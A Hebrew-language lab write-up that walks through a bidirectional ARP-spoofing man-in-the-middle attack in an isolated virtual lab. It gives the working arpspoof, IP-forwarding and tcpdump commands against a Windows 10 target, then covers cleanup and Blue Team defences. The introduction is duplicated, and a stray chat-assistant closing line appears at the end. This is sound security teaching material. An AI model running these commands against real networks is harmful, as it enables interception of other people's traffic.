 ARP Spoofing
 סקירה כללית

 <img width="1649" height="800" alt="image" src="https://github.com/user-attachments/assets/90d57fca-e25f-42c9-9f44-b938522f5d1e" />

מעבדה זו מדגימה מתקפת **Man-in-the-Middle (MITM)** באמצעות **התחזות ARP דו-כיוונית (Bidirectional ARP Spoofing)** בסביבת מעבדה וירטואלית מבודדת. מטרת התרגיל היא להשתלב בתווך התקשורת שבין מכונת יעד (Windows 10) לבין ה-Default Gateway באמצעות הכלי `arpspoof`, לשמור על רציפות התקשורת של הקורבן בעזרת הפעלת IP Forwarding בלינוקס, ולאמת את יירוט החבילות בזמן אמת באמצעות `tcpdump`.

* **המדריך המלא באתר:** [ARP Spoofing & Man-in-the-Middle – More-Ways Hacking](https://hacking.more-ways.co.il/network-hacking/arp-spoofing-man-in-the-middle)
* **סרטון הדגמה מלא ביוטיוב:** [מתקפת Man-In-The-Middle (MITM) – מדריך ARP Spoofing דו-כיווני עם arpspoof ב-Kali Linux](https://www.youtube.com/watch?v=hUol4yQui-k&list=PLJIo4QzN_9oo)

> **הבהרה אתית:** תיעוד זה והסרטון הנלווה נוצרו למטרות לימוד, מחקר והעמקת הידע באבטחת מידע וסייבר בלבד. יש לבצע בדיקות ופעולות מסוג זה אך ורק בסביבות מעבדה מבודדות או על מערכות שיש עבורן הרשאה מפורשת.

---

## ארכיטקטורת המעבדה

| תפקיד ברשת | מערכת הפעלה | כתובת IP | כתובת MAC | ממשק רשת |
| :--- | :--- | :--- | :--- | :--- |
| **תוקף (Attacker)** | Kali Linux | `192.168.86.135` | `00:0c:29:58:12:36` | `eth0` |
| **יעד (Victim)** | Windows 10 | `192.168.86.133` | `00:0c:29:d7:6f:ee` | `Ethernet0` |
| **שער ברירת מחדל (Gateway)** | NAT Router (VMware) | `192.168.86.2` | `00:50:56:e6:25:4a` | — |

---

## שלבי הכנה ואיסוף מידע (Reconnaissance)

1. **בדיקת ממשק הרשת וטבלת ה-ARP ב-Kali Linux:**
   ```bash
   ifconfig eth0
   arp -a


## סקירה כללית
מעבדה זו מדגימה מתקפת **Man-in-the-Middle (MITM)** באמצעות **התחזות ARP דו-כיוונית (Bidirectional ARP Spoofing)** בסביבת מעבדה וירטואלית מבודדת. מטרת התרגיל היא להשתלב בתווך התקשורת שבין מכונת יעד (Windows 10) לבין ה-Default Gateway באמצעות הכלי `arpspoof`, לשמור על רציפות התקשורת של הקורבן בעזרת הפעלת IP Forwarding בלינוקס, ולאמת את יירוט החבילות בזמן אמת באמצעות `tcpdump`.

* **המדריך המלא באתר:** [ARP Spoofing & Man-in-the-Middle – More-Ways Hacking](https://hacking.more-ways.co.il/network-hacking/arp-spoofing-man-in-the-middle)
* **סרטון הדגמה מלא ביוטיוב:** [מתקפת Man-In-The-Middle (MITM) – מדריך ARP Spoofing דו-כיווני עם arpspoof ב-Kali Linux](https://www.youtube.com/watch?v=hUol4yQui-k&list=PLJIo4QzN_9oo)

> **הבהרה אתית:** תיעוד זה והסרטון הנלווה נוצרו למטרות לימוד, מחקר והעמקת הידע באבטחת מידע וסייבר בלבד. יש לבצע בדיקות ופעולות מסוג זה אך ורק בסביבות מעבדה מבודדות או על מערכות שיש עבורן הרשאה מפורשת.

---

## ארכיטקטורת המעבדה

| תפקיד ברשת | מערכת הפעלה | כתובת IP | כתובת MAC | ממשק רשת |
| :--- | :--- | :--- | :--- | :--- |
| **תוקף (Attacker)** | Kali Linux | `192.168.86.135` | `00:0c:29:58:12:36` | `eth0` |
| **יעד (Victim)** | Windows 10 | `192.168.86.133` | `00:0c:29:d7:6f:ee` | `Ethernet0` |
| **שער ברירת מחדל (Gateway)** | NAT Router (VMware) | `192.168.86.2` | `00:50:56:e6:25:4a` | — |

---

## שלבי הכנה ואיסוף מידע (Reconnaissance)

1. **בדיקת ממשק הרשת וטבלת ה-ARP ב-Kali Linux:**
   ```bash
   ifconfig eth0
   arp -a

```

2. **בדיקת הגדרות ה-IP וטבלת ה-ARP ההתחלתית ב-Windows 10:**
```cmd
ipconfig
arp -a

```

<img width="1657" height="916" alt="image" src="https://github.com/user-attachments/assets/10809a14-7898-4ea1-9152-6cfddb44699e" />

*תוצאה ראשונית:* הכתובת `192.168.86.2` ממופה לכתובת ה-MAC המקורית של הנתב (`00-50-56-e6-25-4a`).

---

## מהלך ביצוע המתקפה

### 1. הפעלת IP Forwarding ב-Kali Linux

לפני תחילת הרעלת טבלאות ה-ARP, יש לאפשר העברת חבילות IPv4 בקרנל של לינוקס כדי שמכונת ה-Kali תתפקד כנתב ותעביר את התעבורה ליעדה מבלי לנתק את הקורבן מהרשת:

```bash
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

```

*(פלט צפוי: `1`)*

### 2. הפעלת ARP Spoofing דו-כיווני

יש לפתוח שני חלונות טרמינל במקביל במכונת ה-Kali ולהריץ את הפקודות בשני הכיוונים:

* **הטעיית מכונת היעד (אומרים ל-Windows 10 שמכונת Kali היא הנתב):**
```bash
arpspoof -i eth0 -t 192.168.86.133 192.168.86.2

```

<img width="1632" height="932" alt="image" src="https://github.com/user-attachments/assets/be6e1f9f-bd2f-4b40-b71c-9ce120ac1269" />

* **הטעיית ה-Gateway (אומרים לנתב שמכונת Kali היא מכונת ה-Windows 10):**
```bash
arpspoof -i eth0 -t 192.168.86.2 192.168.86.133

```



---

## אימות וניתוח תעבורה

### 1. אימות שינוי טבלת ה-ARP במכונת היעד (Windows 10)

הרצת הפקודה הבאה ב-Command Prompt של Windows 10:

```cmd
arp -a

```

* **תוצאה:** כתובת ה-MAC המשויכת ל-Gateway (`192.168.86.2`) משתנה מ-`00-50-56-e6-25-4a` לכתובת ה-MAC של מכונת ה-Kali (`00-0c-29-58-12-36`).

### 2. בדיקת רציפות תקשורת וערך TTL (Windows 10)

```cmd
ping 192.168.86.2

```
<img width="1654" height="929" alt="image" src="https://github.com/user-attachments/assets/e1ecf9c4-22e0-45d9-83f9-a45722d76755" />


* **תוצאה:** `0% packet loss` מאשר שמנגנון ה-`ip_forward` מעביר את החבילות בהצלחה. בנוסף, ערך ה-TTL בתשובה יורד ל-`TTL=127` (לעומת `TTL=128` כברירת מחדל ב-Windows), מה שמעיד על מעבר דרך תחנת ניתוב נוספת (Hop) בדרך — מכונת ה-Kali.

### 3. ניטור תעבורה בזמן אמת (Kali Linux)

האזנה לתעבורת הרשת של מכונת היעד דרך ממשק `eth0` תוך סינון חבילות ה-ARP החוזרות:

```bash
tcpdump -i eth0 host 192.168.86.133 and not arp

```

---

## סיום וניקוי המעבדה (Cleanup)

1. לחיצה על `Ctrl + C` בשני חלונות ה-`arpspoof` (הכלי שולח אוטומטית חבילות ARP מתקנות לשחזור כתובות ה-MAC המקוריות).
2. כיבוי העברת החבילות ב-Kali Linux:
```bash
echo 0 | sudo tee /proc/sys/net/ipv4/ip_forward

```

<img width="1673" height="905" alt="image" src="https://github.com/user-attachments/assets/afa5905c-b7cf-4621-8078-10934398032d" />

3. ניקוי מטמון ה-ARP ב-Windows 10 (בחלון CMD עם הרשאות מנהל):
```cmd
arp -d *

```



---

## זיהוי והגנה (נקודת מבט של Blue Team)

* **Dynamic ARP Inspection (DAI):** הגדרת מתגים (Switches) לאימות חבילות ARP מול טבלת DHCP Snooping וחסימת תשובות ARP מזויפות.
* **רשומות ARP סטטיות (Static ARP):** קיבוע כתובת ה-MAC של רכיבים קריטיים ברשת (כגון ה-Default Gateway) בתחנות קצה רגישות באמצעות `arp -s`.
* **ניטור רשת ומערכות IDS:** התראה על הצפות של חבילות Gratuitous ARP, כפילויות במיפוי IP ל-MAC או שינוי פתאומי של כתובת ה-MAC של הנתב.
* **הצפנת תעבורה:** אכיפת פרוטוקולים מוצפנים (HTTPS, SSH, TLS) למניעת חשיפת מידע רגיש וסיסמאות גם במקרה של יירוט תעבורה ברשת המקומית.

```

אם תרצה שאצור עבורך את זה גם כקובץ `README.md` להורדה או שאוסיף חלק מהתוכן מהעמוד באתר (אם תדביק כאן קטע ממנו), תגיד לי!

```
